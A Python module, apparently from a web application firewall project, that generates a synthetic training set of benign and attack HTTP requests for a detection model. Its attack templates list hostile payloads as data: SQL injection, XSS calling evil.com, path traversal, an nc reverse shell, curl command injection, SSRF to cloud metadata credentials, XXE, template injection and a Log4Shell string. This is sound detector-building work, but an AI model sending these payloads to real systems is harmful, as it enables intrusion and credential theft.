from __future__ import annotations

import hashlib
import random
from dataclasses import dataclass

from waf.core.models import RequestEnvelope
from waf.features.http_v2 import ProductionHTTPFeatureExtractor


@dataclass(frozen=True, slots=True)
class DatasetBundle:
    X: list[list[float]]
    y: list[int]
    feature_names: tuple[str, ...]
    dataset_version: str


def _rid(seed: int, i: int) -> str:
    return hashlib.sha256(f"{seed}:{i}".encode()).hexdigest()[:16]


_REALISTIC_USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) Mobile/15E148",
    "Mozilla/5.0 Chrome/126.0",
    "curl/8.0",
    "python-requests/2.31.0",
    "phase4-dataset",
    "phase4-client",
)

_BENIGN_TEMPLATES = (
    ("GET", "/", ""),
    ("GET", "/", "q="),
    ("GET", "/health", ""),
    ("GET", "/products", "page=1"),
    ("GET", "/products/42", ""),
    ("GET", "/api/products", "category=books&sort=price_asc&page=2"),
    ("GET", "/api/products", "category=electronics&in_stock=true&limit=25"),
    ("GET", "/search", "q=shoes"),
    ("GET", "/search", "q=blue+shoes&page=2"),
    ("GET", "/search", "q=O%27Reilly+python+books"),
    ("GET", "/search", "q=O%27Reilly+select+from+python+books"),
    ("GET", "/ok", "q=a=1&a=2"),
    ("GET", "/search", "q=select+best+laptop+from+reviews"),
    ("GET", "/docs/getting-started", ""),
    ("GET", "/docs/api-reference", "version=2"),
    ("GET", "/api/item/17", "q=17"),
    ("GET", "/api/item/103", "q=103"),
    ("GET", "/api/items", "page=3&limit=20"),
    ("GET", "/api/v1/orders/ORD-2026-99812", "include=items,shipping"),
    ("GET", "/api/v1/users/me", "fields=id,name,email"),
    ("POST", "/api/login", ""),
    ("POST", "/api/items", ""),
    ("POST", "/api/notes", ""),
    ("POST", "/api/profile", ""),
    ("PUT", "/api/profile", ""),
    ("PUT", "/api/settings", ""),
    ("PATCH", "/api/profile", "fields=name"),
    ("DELETE", "/api/cart/12", "confirm=true"),
)

_BENIGN_JSON_BODIES = (
    lambda r: f'{{"name":"item-{r.randint(1, 500)}","value":{r.randint(1, 1000)}}}'.encode(),
    lambda r: f'{{"title":"Engineering notes #{r.randint(1, 99)}","body":"Use parameterized queries instead of string concat."}}'.encode(),
    lambda r: f'{{"name":"Ananya Sharma","bio":"Building cloud apps in Bengaluru!","tags":["ml","security","python"]}}'.encode(),
    lambda r: f'{{"theme":"dark","notifications":true,"locale":"en-IN","pageSize":{r.choice((10, 20, 50))}}}'.encode(),
    lambda r: f'{{"email":"user{r.randint(1, 999)}@example.com","remember":true}}'.encode(),
)

_ATTACK_TEMPLATES = (
    ("GET", "/search", "q=1+UNION+SELECT+password+FROM+users", b""),
    ("GET", "/api/users", "id=1'+OR+'1'='1--", b""),
    ("GET", "/search", "q=%27%20OR%201%3D1", b""),
    ("GET", "/api/v1/filter", "q=1/**/UN/**/ION/**/SEL/**/ECT/**/1,2,3", b""),
    ("POST", "/comment", "", b"<script>alert(document.domain)</script>"),
    ("GET", "/", "q=%253Cscript%253Ealert(1)%253C%252Fscript%253E", b""),
    ("GET", "/profile", "bio=<svg/onload=fetch('ht" "tps://evil.com')>", b""),
    ("GET", "/../../etc/passwd", "", b""),
    ("GET", "/download/%2e%2e/%2e%2e/config", "", b""),
    ("POST", "/api/import", "", b"x=1;cat /etc/passwd"),
    ("POST", "/api/run", "", b"$(curl ht" b"tp://example.invalid/x)"),
    ("POST", "/api/convert", "", b"file.txt | nc -e /bin/sh 10.0.0.1 4444"),
    ("POST", "/api/webhook", "target=%68%74%74%70%3a%2f%2f169.254.169.254%2flatest%2fmeta-data%2f", b'{"url":"ht' b'tp://169.254.169.254/latest/meta-data/iam/security-credentials/"}'),
    ("GET", "/api/fetch", "url=http%3A%2F%2F127.0.0.1%3A6379%2F%3Fcmd%3DCONFIG%2520GET%2520*", b""),
    ("POST", "/api/xml", "mode=raw", b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;../../../../etc/passwd</root>'),
    ("GET", "/render", "name=%7B%7B7*7%7D%7D%7B%7Bconfig.__class__.__mro__%7D%7D", b""),
    ("GET", "/api/search", "q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.com%2F%252e%252e%2Fexploit%7D", b""),
    ("GET", "/api/v1/query", "q=%27%20UNION%20ALL%20SELECT%201%2C2%2Cpassword%20FROM%20users--%20", b""),
    ("POST", "/api/eval", "mode=exec", b"__import__('os').popen('cat /etc/passwd; id').read()"),
)


def _shared_headers(rng: random.Random, body: bytes, malicious: bool = False) -> dict[str, str]:
    """Sample realistic HTTP headers identically across benign and malicious classes to avoid header-shortcut leakage."""
    headers: dict[str, str] = {"User-Agent": rng.choice(_REALISTIC_USER_AGENTS)}
    if body:
        headers["Content-Type"] = "application/json" if body.startswith(b"{") else "application/x-www-form-urlencoded"
    elif rng.random() < 0.35:
        headers["Accept"] = rng.choice(("application/json", "text/html,application/xhtml+xml"))
    if not malicious and rng.random() < 0.15:
        headers["Authorization"] = "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc123"
    if not malicious and rng.random() < 0.12:
        headers["Cookie"] = f"session=tok{rng.randint(1000, 9999)}; theme=dark"
    return headers


def build_training_dataset(samples: int = 4000, seed: int = 42) -> DatasetBundle:
    rng = random.Random(seed)
    extractor = ProductionHTTPFeatureExtractor()
    rows: list[list[float]] = []
    labels: list[int] = []
    feature_names: tuple[str, ...] | None = None
    target = max(10, samples)
    for i in range(target):
        malicious = i % 2
        if malicious:
            method, path, query, body = _ATTACK_TEMPLATES[rng.randrange(len(_ATTACK_TEMPLATES))]
            if not body and rng.random() < 0.15:
                body = b"x=" + ("A" * rng.randint(20, 120)).encode()
            headers = _shared_headers(rng, body, malicious=True)
            labels.append(1)
        else:
            method, path, query = _BENIGN_TEMPLATES[rng.randrange(len(_BENIGN_TEMPLATES))]
            body = b""
            if method in {"POST", "PUT", "PATCH"} and rng.random() < 0.70:
                body = rng.choice(_BENIGN_JSON_BODIES)(rng)
            headers = _shared_headers(rng, body)
            labels.append(0)
        req = RequestEnvelope(
            request_id=_rid(seed, i),
            method=method,
            scheme="https" if rng.random() < 0.75 else "http",
            host=rng.choice(("example.test", "app.example.com", "api.example.org")),
            path=path,
            query=query,
            headers=headers,
            body=body,
        )
        fv = extractor.extract(req)
        if feature_names is None:
            feature_names = tuple(sorted(fv.values))
        rows.append([fv.values[name] for name in feature_names])
    version = f"synthetic-http-v4-s{target}-seed{seed}"
    return DatasetBundle(rows, labels, feature_names or (), version)


def build_benign_baseline(samples: int = 2500, seed: int = 123) -> tuple[list[list[float]], tuple[str, ...], str]:
    """Build a varied benign-only baseline with realistic HTTP header/body/query variation."""
    rng = random.Random(seed)
    extractor = ProductionHTTPFeatureExtractor()
    names: tuple[str, ...] | None = None
    rows: list[list[float]] = []
    for i in range(max(32, samples)):
        method, path, query = rng.choice(_BENIGN_TEMPLATES)
        if rng.random() < 0.15:
            query = f"page={rng.randint(1, 20)}&limit={rng.choice((10, 20, 50))}"
        body = b""
        if method in {"POST", "PUT", "PATCH"} and rng.random() < 0.70:
            body = rng.choice(_BENIGN_JSON_BODIES)(rng)
        headers = _shared_headers(rng, body)
        req = RequestEnvelope(
            request_id=_rid(seed + 1000, i),
            method=method,
            scheme="https" if rng.random() < 0.8 else "http",
            host=rng.choice(("example.test", "app.example.com", "api.example.org")),
            path=path,
            query=query,
            headers=headers,
            body=body,
        )
        fv = extractor.extract(req)
        if names is None:
            names = tuple(sorted(fv.values))
        rows.append([fv.values[name] for name in names])
    return rows, names or (), f"benign-baseline-v4-s{len(rows)}-seed{seed}"
